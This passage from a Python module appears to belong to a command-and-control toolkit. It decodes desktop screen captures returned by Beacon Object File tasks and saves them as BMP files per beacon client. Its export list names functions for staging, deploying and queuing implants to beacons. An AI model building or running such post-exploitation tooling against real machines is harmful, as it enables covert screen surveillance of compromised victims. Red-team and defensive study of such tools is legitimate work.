    header += (2835).to_bytes(4, "little")
    header += (256).to_bytes(4, "little")
    header += (256).to_bytes(4, "little")
    palette = bytearray()
    for value in range(256):
        palette += bytes([value, value, value, 0])
    rows = bytearray()
    for y in range(height - 1, -1, -1):
        row = gray[y * width : (y + 1) * width]
        rows += row
        rows += b"\x00" * (row_size - width)
    return bytes(header) + bytes(palette) + bytes(rows)


def save_desktop_capture(
    client_id: str,
    output: str,
    config: BofDeliveryConfig | None = None,
) -> str | None:
    """Decode the latest capture block of one BOF output into a BMP.

    Args:
        client_id: Beacon client id, used in the artefact filename.
        output: Beacon history ``output`` field.
        config: Optional delivery configuration override.

    Returns:
        The saved artefact path, or None when the output holds no
        complete capture block.
    """
    capture = extract_desktop_capture(output)
    if not capture:
        return None
    try:
        gray = expand_rle_gray(capture["raw"], capture["width"], capture["height"])
    except ValueError as exc:
        log.warning("desktop capture truncated for %s: %s", client_id, exc)
        return None
    bmp = gray_to_bmp(gray, capture["width"], capture["height"])
    cfg = config or BofDeliveryConfig()
    out_dir = Path(cfg.sessions_dir) / _SCREENSHOT_DIRNAME
    out_dir.mkdir(parents=True, exist_ok=True)
    stamp = datetime.now(UTC).strftime("%Y%m%dT%H%M%SZ")
    path = out_dir / f"{sanitize_client_id(client_id)}_{stamp}_{capture['width']}x{capture['height']}.bmp"
    path.write_bytes(bmp)
    return str(path)


__all__ = [
    "BofDeliveryConfig",
    "ClientAddon",
    "beacon_for_target",
    "bof_results",
    "c2_reachable",
    "delivery_command",
    "deploy_client",
    "desktop_bof_for_client",
    "extract_desktop_capture",
    "expand_rle_gray",
    "gray_to_bmp",
    "load_client_addon",
    "queue_to_beacon",
    "recent_beacons",
    "run_bof",
    "run_bof_train",
    "save_desktop_capture",
    "stage_bof",
    "stage_client",
    "staging_dir",
    "wait_for_beacon",
]
